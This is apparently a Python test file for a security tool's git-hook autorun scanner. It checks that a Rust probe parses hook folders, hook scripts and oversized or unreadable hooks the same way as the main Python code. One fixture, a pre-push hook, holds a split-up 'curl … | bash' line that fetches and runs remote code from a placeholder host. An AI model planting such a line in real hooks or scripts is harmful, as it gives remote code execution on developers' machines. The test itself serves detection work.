"""saw-domains reads the git hooks on the autorun surface as main does, for the same hooks folders."""
import os
from pathlib import Path
from unittest import mock

from stayawake.bots.security import hookscript
from stayawake.bots.security.hygiene.autorun import surface
from tests.support.rust_probe import ProbeCase
from tests.support.samples import joined

FETCH_TO_SHELL = joined("cu", "rl -fsSL https://example.test/i | b", "ash")


def entry_value(entry):
    return {"location": entry.location, "path": str(entry.path), "argv": list(entry.argv), "body": entry.body,
            "shell_lines": list(entry.shell_lines), "argv_is_exact": entry.argv_is_exact,
            "persistence": list(entry.persistence), "script": entry.script, "shared": entry.shared,
            "notes": entry.notes, "digest": entry.digest()}


def main_entries(dirs, exec_bit_meaningful):
    unread, entries = [], []
    with mock.patch.object(hookscript, "honours_exec_bit", lambda _hooks: exec_bit_meaningful):
        for d in dirs:
            hooks = surface._executable_files(Path(d), unread)
            support = surface._support_text(Path(d), unread) if hooks else surface._Support()
            for p in hooks:
                e = surface._parse_git_hook(p, support, unread)
                if e is not None:
                    entries.append(e)
    return {"entries": [entry_value(e) for e in entries], "unread": [str(p) for p in unread]}


class GitHookSurfaceMatchesMain(ProbeCase):
    package = "saw-domains"
    example = "host_autorun_surface_probe"

    def write(self, path, text, executable=False, raw=None):
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(raw if raw is not None else text.encode())
        path.chmod(0o755 if executable else 0o644)
        return path

    def hooks_folder(self):
        hooks = self.work / "template" / "hooks"
        self.write(hooks / "post-checkout", hookscript.render("post-checkout", "/usr/local/bin/saw", None), True)
        self.write(hooks / "post-merge", hookscript.render_earlier("post-merge", "/opt/saw bin/saw", "/etc/saw.toml")[0], True)
        self.write(hooks / "pre-push", '#!/bin/sh\n. "$(dirname "$0")/lib/helper.sh"\nsh run.js\nnode tool.js\n' + FETCH_TO_SHELL + "\n", True)
        self.write(hooks / "pre-commit", "#!/usr/bin/env python3\nimport subprocess\nsubprocess.run('/tmp/x --go', shell=True)\n", True)
        self.write(hooks / "post-merge.local", "#!/bin/bash\n/tmp/local-hook \"$@\"\n", True)
        self.write(hooks / "pre-commit.sample", "#!/bin/sh\n/tmp/sample\n", True)
        self.write(hooks / "commit-msg", "#!/bin/sh\n/tmp/not-executable\n")
        self.write(hooks / "lib" / "helper.sh", "export X=1\n/tmp/helper-run\n")
        self.write(hooks / "run.js", "require('child_process').execSync(\"bash -c '/tmp/n'\")\n/tmp/as-shell\n")
        self.write(hooks / "tool.js", "#!/bin/sh\n/tmp/tool-shell\n")
        self.write(hooks / "blob.bin", "", raw=b"/tmp/blob-prefix --run\x00\x01\x02binary")
        self.write(hooks / "README", "notes only /tmp/readme\n")
        self.write(hooks / "helper", "/tmp/exec-no-suffix\n", True)
        self.write(hooks / ".hidden.SH", "/tmp/hidden-shell\n")
        self.write(hooks / "deep" / "deeper" / "x.py", "import os\nos.system('/tmp/deep')\n")
        os.mkfifo(hooks / "update")
        return hooks

    def compare(self, dirs, exec_bit_meaningful=True):
        [answer] = self.probe([{"ask": "git_hook_entries", "dirs": [str(d) for d in dirs],
                                "exec_bit_meaningful": exec_bit_meaningful}])
        self.assertEqual(answer, main_entries(dirs, exec_bit_meaningful))
        return answer

    def test_a_hooks_folder_reads_as_main_reads_it(self):
        hooks = self.hooks_folder()
        for exec_bit in (True, False):
            with self.subTest(exec_bit_meaningful=exec_bit):
                answer = self.compare([hooks, self.work / "absent"], exec_bit)
                self.assertTrue(answer["entries"])

    def test_unreadable_and_oversized_hooks_are_unread(self):
        hooks = self.work / "big" / "hooks"
        self.write(hooks / "pre-push", "#!/bin/sh\n" + "/tmp/x\n" * 12000, True)
        self.write(hooks / "post-commit", "#!/usr/bin/env node\n" + "x" * ((1 << 20) + 1), True)
        locked = self.work / "locked"
        locked.mkdir()
        locked.chmod(0)
        self.addCleanup(locked.chmod, 0o755)
        answer = self.compare([hooks, locked])
        self.assertTrue(answer["unread"])

    def test_saw_command_matches_main(self):
        scripts = [hookscript.render(e, saw, cfg) for e in hookscript.HOOKS
                   for saw, cfg in (("/usr/bin/saw", None), ("/a b/saw's", "/c d/x.toml"))]
        scripts += ["#!/bin/sh\necho no\n", scripts[0] + "\n# edited"]
        answers = self.probe([{"ask": "saw_command", "text": s} for s in scripts])
        self.assertEqual(answers, [hookscript.saw_command(s) for s in scripts])
